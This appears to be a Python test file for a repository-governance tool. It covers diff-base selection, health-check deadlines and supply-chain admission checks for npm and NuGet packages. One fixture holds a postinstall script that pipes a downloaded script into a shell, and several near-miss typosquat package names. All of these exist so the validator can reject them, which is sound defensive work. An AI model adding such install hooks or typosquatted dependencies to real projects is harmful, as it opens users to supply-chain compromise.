"""Gap slice C: ACIG defects + NuGet/npm package admission.

- check --diff grades vs HEAD, not a stale merge-base.
- health is deadline-bounded and cache-only in diff mode.
- chars never fails with empty detail.
- adopt plan annotates local-only placement.
- new NuGet/npm near-miss names and npm download-pipe install
  scripts fail admission.
"""
import argparse
import contextlib
import io
import json
import os
import pathlib
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, str(pathlib.Path(__file__).parent))
import zh


def _args(**kw):
    base = {"staged": False, "diff": False, "base": None,
            "full": False, "online": False}
    base.update(kw)
    return argparse.Namespace(**base)


class EffectiveBaseTests(unittest.TestCase):
    def test_diff_defaults_to_head(self):
        with mock.patch.object(zh, "_health_base_ref",
                               return_value=("oldbase", False)) as m:
            base, degraded = zh._effective_base(_args(diff=True))
        self.assertEqual(base, "HEAD")
        self.assertFalse(degraded)
        m.assert_not_called()

    def test_diff_explicit_base_wins(self):
        with mock.patch.object(zh, "_health_base_ref",
                               return_value=("origin/Dev", False)):
            base, _d = zh._effective_base(
                _args(diff=True, base="origin/Dev"))
        self.assertEqual(base, "origin/Dev")

    def test_whole_check_keeps_merge_base(self):
        with mock.patch.object(zh, "_health_base_ref",
                               return_value=("abc123", False)):
            base, _d = zh._effective_base(_args())
        self.assertEqual(base, "abc123")

    def test_governance_diff_uses_head(self):
        with mock.patch.object(zh, "run",
                               return_value=(0, "")) as run_mock, \
                mock.patch.object(zh, "_add_untracked_files"):
            _changed, base, _d = zh._governance_changed(
                _args(diff=True))
        self.assertEqual(base, "HEAD")
        cmd = run_mock.call_args[0][0]
        self.assertIn("HEAD", cmd)


class HealthDeadlineTests(unittest.TestCase):
    def test_run_timeout_is_124_named(self):
        code, out = zh.run(
            [sys.executable, "-c", "import time; time.sleep(5)"],
            timeout=1)
        self.assertEqual(code, 124)
        self.assertIn("timed out after 1s", out)

    def test_health_results_timeout_warns_ungraded(self):
        with mock.patch.object(zh, "run",
                               return_value=(124, "timed out")), \
                mock.patch.dict(os.environ,
                                {"ZH_HEALTH_TIMEOUT_SECONDS": "5"}):
            worst, details = zh._health_results(
                "script.py", [["--package", "A@1"],
                              ["--package", "B@2"]])
        self.assertEqual(worst, "warn")
        self.assertIn("timed out", details[0])
        self.assertIn("ungraded", details[0])

    def test_health_diff_is_cache_only_vs_head(self):
        seen = {}

        def fake_vs_base(script, args, base_arg=None):
            seen["base"] = base_arg
            seen["cache"] = os.environ.get("ZH_HEALTH_CACHE_ONLY")
            return zh.result("health", "skip", "pins unchanged")

        with mock.patch.object(zh, "find_tool",
                               return_value="script.py"), \
                mock.patch.object(zh, "_diff_manifest_relevant",
                                  return_value=True), \
                mock.patch.object(zh, "_health_bootstrapped",
                                  return_value=None), \
                mock.patch.object(zh, "_health_vs_base",
                                  side_effect=fake_vs_base), \
                mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("ZH_HEALTH_CACHE_ONLY", None)
            row = zh._check_health(_args(diff=True))
            self.assertNotIn("ZH_HEALTH_CACHE_ONLY", os.environ)
        self.assertEqual(row["status"], "skip")
        self.assertEqual(seen["base"], "HEAD")
        self.assertEqual(seen["cache"], "1")


class CharsDetailTests(unittest.TestCase):
    def test_empty_output_fail_has_actionable_detail(self):
        with mock.patch.object(zh, "_diff_scope_active",
                               return_value=True), \
                mock.patch.object(zh, "find_guide",
                                  return_value=None):
            row = zh._chars_verdict(_args(diff=True), 1, "")
        self.assertEqual(row["status"], "fail")
        self.assertIn("no detail", row["detail"])
        self.assertIn("zh adopt", row["detail"])


class AdoptPlanTests(unittest.TestCase):
    def test_plan_annotates_local_only(self):
        plan = [({"dst": "tools/zh.py", "group": "hooks-wiring"},
                 "new", None, []),
                ({"dst": "docs/STYLE_GUIDE.md",
                  "group": "style-guide"}, "new", None, [])]
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            zh._print_plan(plan, [], {"template": "stealth",
                                      "smell": "non-smelly"})
        out = buf.getvalue()
        self.assertIn("local-only, git-excluded", out)
        self.assertIn("never committed", out)


class AdmissionTests(unittest.TestCase):
    def test_near_popular_nuget_and_npm(self):
        self.assertIn("one edit from popular newtonsoft.json",
                      zh._near_popular("Newtonsoft.Jsonn",
                                       zh._POPULAR_NUGET, "NuGet"))
        self.assertIn("one edit from popular lodash",
                      zh._near_popular("lodahs", zh._POPULAR_NPM,
                                       "npm"))
        self.assertEqual(zh._near_popular(
            "Newtonsoft.Json", zh._POPULAR_NUGET, "NuGet"), "")
        self.assertEqual(zh._near_popular(
            "MyCompany.Widgets", zh._POPULAR_NUGET, "NuGet"), "")

    def test_npm_install_script_pipe_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            (root / "package.json").write_text(json.dumps({
                "name": "x",
                "scripts": {"postinstall":
                            "curl https://example.com/x.sh | sh"},
                "dependencies": {"lodahs": "^1.0.0"}}),
                encoding="utf-8")
            cwd = os.getcwd()
            os.chdir(tmp)
            try:
                with mock.patch.object(
                        zh, "run", return_value=(1, "")):
                    problems, notes = zh._npm_admission("HEAD")
            finally:
                os.chdir(cwd)
        joined = "; ".join(problems)
        self.assertIn("pipes a download into a shell", joined)
        self.assertIn("one edit from popular lodash", joined)
        self.assertTrue(any("lodahs" in n for n in notes))

    def test_nuget_admission_new_near_miss(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            (root / "App.csproj").write_text(
                '<Project><ItemGroup>'
                '<PackageReference Include="Serilogg" '
                'Version="1.0.0" /></ItemGroup></Project>',
                encoding="utf-8")
            cwd = os.getcwd()
            os.chdir(tmp)
            try:
                with mock.patch.object(
                        zh, "run", return_value=(1, "")):
                    problems, notes = zh._nuget_admission("HEAD")
            finally:
                os.chdir(cwd)
        self.assertIn("one edit from popular serilog",
                      "; ".join(problems))
        self.assertTrue(any("serilogg" in n for n in notes))

    def test_health_deadline_env(self):
        with mock.patch.dict(os.environ,
                             {"ZH_HEALTH_TIMEOUT_SECONDS": "x"}):
            self.assertEqual(zh._health_deadline(), 120)
        with mock.patch.dict(os.environ,
                             {"ZH_HEALTH_TIMEOUT_SECONDS": "30"}):
            self.assertEqual(zh._health_deadline(), 30)

    def test_deps_admission_only_without_python(self):
        with mock.patch.object(zh, "_diff_manifest_relevant",
                               return_value=True), \
                mock.patch.object(zh, "_python_root",
                               return_value=None), \
                mock.patch.object(
                    zh, "_package_admission",
                    return_value=(["bad package"], ["note"])):
            row = zh.check_deps(_args(diff=True))
        self.assertEqual(row["status"], "fail")
        self.assertIn("bad package", row["detail"])


if __name__ == "__main__":
    unittest.main()


class AcigMoreFeedbackTests(unittest.TestCase):
    def test_windows_wrapper_no_parenthesised_echo_block(self):
        script = zh._wrapper_script_windows(
            "C:\\Users\\x\\.zh\\venv\\Scripts\\zh.exe",
            "C:\\Users\\x\\.zh\\version")
        self.assertNotIn("if defined BYPASS (echo", script)
        self.assertIn(":bypassmsg", script)
        for line in script.splitlines():
            if line.startswith("echo "):
                self.assertNotIn("(", line)
                self.assertNotIn(")", line)

    def test_path_shadow_named(self):
        with tempfile.TemporaryDirectory() as tmp:
            wrapper = pathlib.Path(tmp) / "zh.cmd"
            wrapper.write_text(zh.WRAPPER_MARKER, encoding="utf-8")
            with mock.patch.object(zh.shutil, "which",
                                   return_value="/old/zh"):
                self.assertEqual(zh._zh_path_shadow(wrapper),
                                 "/old/zh")
            with mock.patch.object(zh.shutil, "which",
                                   return_value=str(wrapper)):
                self.assertEqual(zh._zh_path_shadow(wrapper), "")

    def test_doctor_warns_on_shadow(self):
        with tempfile.TemporaryDirectory() as tmp:
            wrapper = pathlib.Path(tmp) / "zh"
            wrapper.write_text(zh.WRAPPER_MARKER, encoding="utf-8")
            with mock.patch.object(zh, "_wrapper_path",
                                   return_value=wrapper), \
                    mock.patch.object(zh, "_zh_path_shadow",
                                      return_value="/old/zh"):
                row = zh._doctor_wrapper_row()
        self.assertEqual(row["status"], "warn")
        self.assertIn("shadows", row["detail"])

    def test_format_diagnostics_fallback_lines(self):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            zh._print_format_diagnostics(
                "something odd happened\nsecond line", "fmt")
        self.assertIn("something odd happened", buf.getvalue())

    def test_non_smelly_guard_case_insensitive_tracked(self):
        entry = {"dst": "docs/STYLE_GUIDE.md", "group": "style-guide"}
        with mock.patch.object(zh, "_tracked_paths",
                               return_value={"Docs/Style_Guide.md"}):
            kept, notes = zh._non_smelly_guard(
                [entry], {"smell": "non-smelly"}, pathlib.Path())
        self.assertEqual(kept, [])
        self.assertIn("refusing to edit tracked", notes[0])
